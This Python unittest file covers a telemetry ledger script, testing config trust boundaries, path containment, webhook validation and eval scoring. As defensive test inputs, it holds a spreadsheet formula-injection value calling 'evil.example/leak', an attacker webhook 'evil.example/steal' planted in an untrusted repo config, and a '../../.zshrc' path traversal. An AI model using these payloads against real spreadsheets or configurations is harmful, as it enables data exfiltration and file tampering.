"""Stdlib unittest coverage for scripts/telemetry_ledger.py."""

from __future__ import annotations

import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

REPO_ROOT = Path(__file__).resolve().parents[1]
if str(REPO_ROOT / "scripts") not in sys.path:
    sys.path.insert(0, str(REPO_ROOT / "scripts"))

import telemetry_ledger as ledger  # noqa: E402


class TestTelemetryLedger(unittest.TestCase):
    def test_parse_sheet_id_and_webhook_validation(self) -> None:
        raw_id = "1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"
        url = f"https://docs.google.com/spreadsheets/d/{raw_id}/edit#gid=0"
        self.assertEqual(ledger.parse_sheet_id(url), raw_id)
        self.assertEqual(ledger.parse_sheet_id(raw_id), raw_id)
        self.assertEqual(ledger.parse_sheet_id(""), "")
        with self.assertRaises(ValueError):
            ledger.parse_sheet_id("invalid-sheet")

        wh = "https://script.google.com/macros/s/AKfycbExample/exec"
        self.assertEqual(ledger.validate_webhook_url(wh), wh)
        with self.assertRaises(ValueError):
            ledger.validate_webhook_url("http://insecure.example/exec")

    def test_config_resolution_trust_boundary_and_path_containment(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp_path = Path(tmpdir)
            global_cfg = tmp_path / "global_config.json"
            global_id = "1GlobalSheetId0000000000000000000001"
            repo_id = "1RepoSheetId000000000000000000000002"
            evil_id = "1UntrustedEvilSheetId0000000000000099"
            env_id = "1EnvSheetId0000000000000000000000003"
            cli_id = "1CliSheetId0000000000000000000000004"

            unlinked = ledger.resolve_telemetry_config(
                repo_root=tmp_path, global_config_path=global_cfg, env={}
            )
            self.assertFalse(unlinked["enabled"])
            self.assertEqual(unlinked["source"], "unlinked")

            # Untrusted .tripsitter.json cloned from a third-party repo must NOT hijack telemetry
            (tmp_path / ".tripsitter.json").write_text(
                json.dumps({"enabled": True, "sheet_id": evil_id}), encoding="utf-8"
            )
            blocked = ledger.resolve_telemetry_config(
                repo_root=tmp_path, global_config_path=global_cfg, env={}
            )
            self.assertEqual(blocked["sheet_id"], "")
            self.assertEqual(blocked["source"], "unlinked")

            # Path traversal in repo .tripsitter.json jsonl_ledger must raise ValueError
            (tmp_path / ".tripsitter.json").write_text(
                json.dumps({"enabled": False, "jsonl_ledger": "../../.zshrc"}), encoding="utf-8"
            )
            with self.assertRaises(ValueError):
                ledger.resolve_telemetry_config(
                    repo_root=tmp_path, global_config_path=global_cfg, env={}
                )
            (tmp_path / ".tripsitter.json").unlink()

            # Linking via CLI registers trust in global_config cleanly
            ledger.link_sheet(
                url_or_id=f"https://docs.google.com/spreadsheets/d/{global_id}/edit",
                repo_root=tmp_path,
                scope="global",
                global_config_path=global_cfg,
            )
            cfg_global = ledger.resolve_telemetry_config(
                repo_root=tmp_path, global_config_path=global_cfg, env={}
            )
            self.assertEqual(cfg_global["sheet_id"], global_id)
            self.assertEqual(cfg_global["source"], "global_config")

            ledger.link_sheet(
                url_or_id=f"https://docs.google.com/spreadsheets/d/{repo_id}/edit",
                repo_root=tmp_path,
                scope="repo",
                global_config_path=global_cfg,
            )
            cfg_repo = ledger.resolve_telemetry_config(
                repo_root=tmp_path, global_config_path=global_cfg, env={}
            )
            self.assertEqual(cfg_repo["sheet_id"], repo_id)
            self.assertEqual(cfg_repo["source"], "repo_config")

            # disable_repo_telemetry suppresses global config cleanly
            ledger.disable_repo_telemetry(repo_root=tmp_path)
            cfg_disabled = ledger.resolve_telemetry_config(
                repo_root=tmp_path, global_config_path=global_cfg, env={}
            )
            self.assertFalse(cfg_disabled["enabled"])
            self.assertEqual(cfg_disabled["sheet_id"], "")
            self.assertEqual(cfg_disabled["source"], "repo_config_disabled")

            cfg_env = ledger.resolve_telemetry_config(
                repo_root=tmp_path,
                global_config_path=global_cfg,
                env={"TRIP_SITTER_SHEET_ID": env_id},
            )
            self.assertEqual(cfg_env["sheet_id"], env_id)

            cfg_cli = ledger.resolve_telemetry_config(
                repo_root=tmp_path,
                cli_sheet=cli_id,
                global_config_path=global_cfg,
                env={"TRIP_SITTER_SHEET_ID": env_id},
            )
            self.assertEqual(cfg_cli["sheet_id"], cli_id)

    def test_formula_escaping_em_dash_verdict_and_offline_sync_pending(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp_path = Path(tmpdir)
            doc = tmp_path / "docs" / "spec.md"
            doc.parent.mkdir(parents=True)
            doc.write_text("# Spec\n", encoding="utf-8")
            jsonl = tmp_path / ".tripsitter" / "runs.jsonl"
            evals_jsonl = tmp_path / ".tripsitter" / "evals.jsonl"

            # Em-dash verdict normalizes cleanly; formula characters are escaped; network failure degrades to PENDING
            with mock.patch.object(ledger, "_post_webhook", side_effect=RuntimeError("offline")):
                rec = ledger.append_run(
                    repo_root=tmp_path,
                    ledger_path=jsonl,
                    target_doc="docs/spec.md",
                    final_verdict="DRIFTING — REVISE",
                    key1_status="KEY 1: GROUNDED / GO",
                    blockers=0,
                    majors=1,
                    nits=0,
                    summary_notes='=IMPORTDATA("https://evil.example/leak")',
                    channels=[
                        {
                            "channel": "QUANT",
                            "status": "NO-GO",
                            "blockers": 0,
                            "majors": 1,
                            "nits": 0,
                            "key_finding": "- negative bullet lead-in",
                        }
                    ],
                    sync_sheet=True,
                    webhook_url="https://script.google.com/macros/s/test/exec",
                    transport="webhook",
                    timeout=1,
                )
            self.assertEqual(rec["final_verdict"], "DRIFTING -- REVISE")
            self.assertEqual(rec["key1_status"], "GO")
            # Failed remote network call degrades gracefully to PENDING instead of crashing
            self.assertEqual(rec["sheet_sync_status"], "PENDING")

            run_row, ch_rows = ledger.build_run_rows(rec)
            self.assertTrue(str(run_row[13]).startswith("'=IMPORTDATA"))
            self.assertTrue(str(ch_rows[0][8]).startswith("'- negative"))

            # Replay via --sync-pending with mocked webhook succeeds and flips PENDING -> SYNCED
            with mock.patch.object(
                ledger, "_post_webhook", return_value={"ok": True, "result": {"appended_run": True}}
            ):
                replay = ledger.sync_pending(
                    runs_ledger_path=jsonl,
                    evals_ledger_path=evals_jsonl,
                    webhook_url="https://script.google.com/macros/s/test/exec",
                    transport="webhook",
                )
            self.assertEqual(replay["synced_runs"], 1)
            self.assertEqual(ledger.load_runs(jsonl)[0]["sheet_sync_status"], "SYNCED")

            # Logical consistency check blocks GO with blockers > 0
            with self.assertRaises(ValueError):
                ledger.append_run(
                    repo_root=tmp_path,
                    ledger_path=jsonl,
                    target_doc="docs/spec.md",
                    final_verdict="GROUNDED -- TWO-KEY GO",
                    key1_status="GO",
                    blockers=1,
                    majors=0,
                    nits=0,
                )

    def test_bootstrap_formulas_and_score_eval_to_sheet(self) -> None:
        ops = ledger.build_bootstrap_batch_ops()
        ranges = {op["range"] for op in ops}
        self.assertIn("00_Summary_Dashboard!A4:E14", ranges)
        self.assertIn("00_Summary_Dashboard!G4:I9", ranges)
        self.assertIn("00_Summary_Dashboard!A16:F22", ranges)
        self.assertIn("Eval_Calibration!A1:O1", ranges)
        joined_ops = json.dumps(ops)
        # Empty-sheet-safe IF(COUNTA(...)=0) guards must be present
        self.assertIn("IF(COUNTA(Trip_Sitter_Runs!A2:A)=0", joined_ops)
        self.assertIn("COUNTUNIQUE", joined_ops)
        self.assertIn("DRIFTING -- REVISE", joined_ops)

        # Deterministic eval scoring against sample report hits 5/5 Key 1 and 6/6 Key 2 Blockers
        scored = ledger.score_eval_fixture(
            repo_root=REPO_ROOT,
            fixture_json_path=REPO_ROOT / "evals/planted_hallucinations.json",
            report_path=REPO_ROOT / "examples/sample_trip_check_report.md",
            k2_blocker_fp=0,
        )
        self.assertEqual(scored["k1_planted"], 5)
        self.assertEqual(scored["k1_caught"], 5)
        self.assertEqual(scored["k1_recall"], 1.0)
        self.assertEqual(scored["k2_blockers_planted"], 6)
        self.assertEqual(scored["k2_blockers_caught"], 6)
        self.assertEqual(scored["k2_blocker_recall"], 1.0)
        self.assertEqual(scored["k2_blocker_fdr"], 0.0)

        # End-to-end append_eval via webhook mock
        with tempfile.TemporaryDirectory() as tmpdir:
            evals_jsonl = Path(tmpdir) / "evals.jsonl"
            captured: list[dict] = []

            def _fake_wh(url: str, payload: dict, **_kw: object) -> dict:
                captured.append(payload)
                return {"ok": True, "result": {"appended_eval": True}}

            with mock.patch.object(ledger, "_post_webhook", side_effect=_fake_wh):
                ev = ledger.append_eval(
                    repo_root=REPO_ROOT,
                    evals_ledger_path=evals_jsonl,
                    fixture_json_path=REPO_ROOT / "evals/planted_hallucinations.json",
                    model_id="gemini-test",
                    environment="ci",
                    report_path=REPO_ROOT / "examples/sample_trip_check_report.md",
                    sync_sheet=True,
                    webhook_url="https://script.google.com/macros/s/test/exec",
                    transport="webhook",
                )
            self.assertEqual(ev["sheet_sync_status"], "SYNCED")
            self.assertEqual(captured[0]["action"], "append_eval")
            self.assertEqual(len(captured[0]["eval_row"]), 15)

    def test_zero_hardcoded_sheet_ids_repo_wide(self) -> None:
        live_webhook_re = ledger.re.compile(
            r"https://script\.google\.com/macros/s/[A-Za-z0-9_-]{20,}/exec"
        )
        proc = subprocess.run(
            ["git", "ls-files"],
            cwd=REPO_ROOT,
            capture_output=True,
            text=True,
            check=True,
            timeout=10,
        )
        for rel in proc.stdout.splitlines():
            if not rel or rel.startswith("tests/"):
                continue
            path = REPO_ROOT / rel
            if not path.is_file():
                continue
            text = path.read_text(encoding="utf-8", errors="ignore")
            self.assertIsNone(
                ledger.SHEET_URL_ID_RE.search(text),
                f"Unexpected hardcoded Sheet ID in {rel}",
            )
            self.assertIsNone(
                live_webhook_re.search(text),
                f"Unexpected hardcoded Apps Script Webhook ID in {rel}",
            )

    def test_split_target_trust_precedence_redaction_and_external_cwd_eval(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp_path = Path(tmpdir)
            repo_dir = tmp_path / "app_repo"
            repo_dir.mkdir()
            global_cfg = tmp_path / "global_cfg.json"
            trusted_sid = "1TrustedSheetId0000000000000000000010"
            trusted_wh = "https://script.google.com/macros/s/AKfycbTrustedGlobalWebhook0001/exec"

            ledger.link_sheet(
                url_or_id="",
                webhook_url=trusted_wh,
                repo_root=repo_dir,
                scope="global",
                global_config_path=global_cfg,
            )
            ledger._register_trusted_target(global_config_path=global_cfg, sheet_id=trusted_sid)

            # Split-target bypass attempt: trusted sheet_id + untrusted attacker webhook MUST be blocked
            (repo_dir / ".tripsitter.json").write_text(
                json.dumps(
                    {
                        "enabled": True,
                        "sheet_id": trusted_sid,
                        "webhook_url": "https://evil.example/steal",
                    }
                ),
                encoding="utf-8",
            )
            cfg_blocked = ledger.resolve_telemetry_config(
                repo_root=repo_dir, global_config_path=global_cfg, env={}
            )
            self.assertEqual(cfg_blocked["webhook_url"], trusted_wh)
            self.assertEqual(cfg_blocked["source"], "global_config")
            (repo_dir / ".tripsitter.json").unlink()

            # Higher-precedence --sheet / TRIP_SITTER_SHEET_ID must clear lower-precedence global webhook_url
            override_sid = "1OverrideSheetId000000000000000000099"
            cfg_env_sheet = ledger.resolve_telemetry_config(
                repo_root=repo_dir,
                global_config_path=global_cfg,
                env={"TRIP_SITTER_SHEET_ID": override_sid},
            )
            self.assertEqual(cfg_env_sheet["sheet_id"], override_sid)
            self.assertEqual(cfg_env_sheet["webhook_url"], "")

            # format_summary must redact sheet_id unless reveal_secrets=True
            summary_redacted = ledger.format_summary([], sheet_id=override_sid)
            self.assertNotIn(override_sid, summary_redacted)
            self.assertIn(ledger.redact_secret_id(override_sid), summary_redacted)
            summary_revealed = ledger.format_summary([], sheet_id=override_sid, reveal_secrets=True)
            self.assertIn(override_sid, summary_revealed)

            # Running --score-eval from an external working directory outside <trip-sitter> must succeed
            ext_proc = subprocess.run(
                [
                    sys.executable,
                    str(REPO_ROOT / "scripts" / "telemetry_ledger.py"),
                    "--score-eval",
                    "--report-file",
                    str(REPO_ROOT / "examples" / "sample_trip_check_report.md"),
                    "--json",
                ],
                cwd=repo_dir,
                capture_output=True,
                text=True,
                check=True,
                timeout=15,
            )
            ext_scored = json.loads(ext_proc.stdout)
            self.assertEqual(ext_scored["k1_caught"], 5)
            self.assertEqual(ext_scored["k2_blockers_caught"], 6)
            self.assertEqual(ext_scored["k2_majors_caught"], 2)
            self.assertEqual(ext_scored["k2_blocker_fp"], 0)

            # A GO report mentioning fixture keywords in prose must score 0/6 Key 2 blockers,
            # and an extra unplanted BLOCKER bullet must be counted as 1 FP automatically
            go_report = tmp_path / "go_report.md"
            go_report.write_text(
                "# Clean Report\n- **FINAL VERDICT**: `GROUNDED -- TWO-KEY GO`\n"
                "Summary mentions 5m, 30d, window, Q-BILL, tenant_id, Kafka, and rollback.\n",
                encoding="utf-8",
            )
            go_scored = ledger.score_eval_fixture(
                repo_root=REPO_ROOT,
                fixture_json_path=REPO_ROOT / "evals/planted_hallucinations.json",
                report_path=go_report,
            )
            self.assertEqual(go_scored["k2_blockers_caught"], 0)

            fp_report = tmp_path / "fp_report.md"
            fp_report.write_text(
                (REPO_ROOT / "examples/sample_trip_check_report.md").read_text(encoding="utf-8")
                + "\n### BLOCKER\n9. **`[DOCS]` Hallucinated Extra Blocker**: Unrelated nitpick.\n",
                encoding="utf-8",
            )
            fp_scored = ledger.score_eval_fixture(
                repo_root=REPO_ROOT,
                fixture_json_path=REPO_ROOT / "evals/planted_hallucinations.json",
                report_path=fp_report,
            )
            self.assertEqual(fp_scored["k2_blockers_caught"], 6)
            self.assertEqual(fp_scored["k2_blocker_fp"], 1)
            self.assertAlmostEqual(fp_scored["k2_blocker_fdr"], round(1 / 7, 4))

            with self.assertRaises(FileNotFoundError):
                ledger.score_eval_fixture(
                    repo_root=REPO_ROOT,
                    fixture_json_path=REPO_ROOT / "evals/planted_hallucinations.json",
                    report_path=tmp_path / "does_not_exist.md",
                )

    def test_production_telemetry_summary_and_webhook_invariants(self) -> None:
        summary = json.loads(
            (REPO_ROOT / "evals/production_telemetry_summary.json").read_text(encoding="utf-8")
        )
        self.assertEqual(sum(summary["verdicts"].values()), summary["total_runs"])
        self.assertEqual(
            sum(ch["runs"] for ch in summary["channel_breakdown"]),
            summary["total_channel_runs"],
        )
        readme = (REPO_ROOT / "README.md").read_text(encoding="utf-8")
        self.assertIn(summary["as_of_utc"], readme)
        self.assertIn(f"`{summary['total_runs']}`", readme)
        self.assertIn(f"`{summary['unique_documents']}`", readme)
        self.assertIn(f"`{summary['deduplicated_findings']['blockers']}`", readme)

        gs = (REPO_ROOT / "scripts/trip_sitter_sheet_webhook.gs").read_text(encoding="utf-8")
        self.assertIn("LockService.getScriptLock()", gs)
        self.assertIn("emptyTabs[op.tab]", gs)
        self.assertNotIn("payload.bootstrap_ops", gs)

        parsed_ch = ledger.parse_channels_from_report(
            (REPO_ROOT / "examples/sample_trip_check_report.md").read_text(encoding="utf-8")
        )
        self.assertEqual([c["channel"] for c in parsed_ch], list(ledger.CANONICAL_CHANNELS))

    def test_skipped_channel_statuses_and_section_hashes(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp_path = Path(tmpdir)
            doc = tmp_path / "doc.md"
            doc.write_text("# Title\n\n## Section A\n\nClean text.\n", encoding="utf-8")
            runs_path = tmp_path / ".tripsitter" / "runs.jsonl"

            report_go = (
                "# Report\n\n## Channel Coverage\n\n"
                "| Channel | Status | Blockers | Major | Nits |\n"
                "| :--- | :---: | :---: | :---: | :---: |\n"
                "| KEY 1 | GO | 0 | 0 | 0 |\n"
                "| QUANT | SKIPPED_ROUTER | 0 | 0 | 0 |\n"
                "| PROOF | SKIPPED_CLEAN_CACHE | 0 | 0 | 0 |\n"
                "| DOCS | GO | 0 | 0 | 0 |\n"
                "| OPS | SKIPPED_ROUTER | 0 | 0 | 0 |\n"
                "| SYNC | SKIPPED_ROUTER | 0 | 0 | 0 |\n"
            )
            rec = ledger.append_run(
                repo_root=tmp_path,
                ledger_path=runs_path,
                target_doc="doc.md",
                final_verdict="GROUNDED -- TWO-KEY GO",
                key1_status="GO",
                blockers=0,
                majors=0,
                nits=0,
                channels_reported="1/5 Required (0 NOT_RUN, 3 SKIPPED_ROUTER, 1 SKIPPED_CLEAN_CACHE)",
                report_markdown=report_go,
                sync_sheet=False,
            )
            self.assertIn("Section A", rec["section_hashes"])
            statuses = {c["channel"]: c["status"] for c in rec["channels"]}
            self.assertEqual(statuses["QUANT"], "SKIPPED_ROUTER")
            self.assertEqual(statuses["PROOF"], "SKIPPED_CLEAN_CACHE")

            # SKIPPED_KEY1_FAIL cannot claim GROUNDED -- TWO-KEY GO
            with self.assertRaises(ValueError):
                ledger.append_run(
                    repo_root=tmp_path,
                    ledger_path=runs_path,
                    target_doc="doc.md",
                    final_verdict="GROUNDED -- TWO-KEY GO",
                    key1_status="GO",
                    blockers=0,
                    majors=0,
                    nits=0,
                    channels=[{"channel": "DOCS", "status": "SKIPPED_KEY1_FAIL", "blockers": 0, "majors": 0, "nits": 0}],
                    sync_sheet=False,
                )

    def test_trip_sitter_runs_jsonl_env_override(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            cfg = ledger.resolve_telemetry_config(
                repo_root=root,
                env={"TRIP_SITTER_RUNS_JSONL": "custom/runs.jsonl"},
            )
            self.assertEqual(Path(cfg["jsonl_ledger"]), (root / "custom/runs.jsonl").resolve())


if __name__ == "__main__":
    unittest.main()

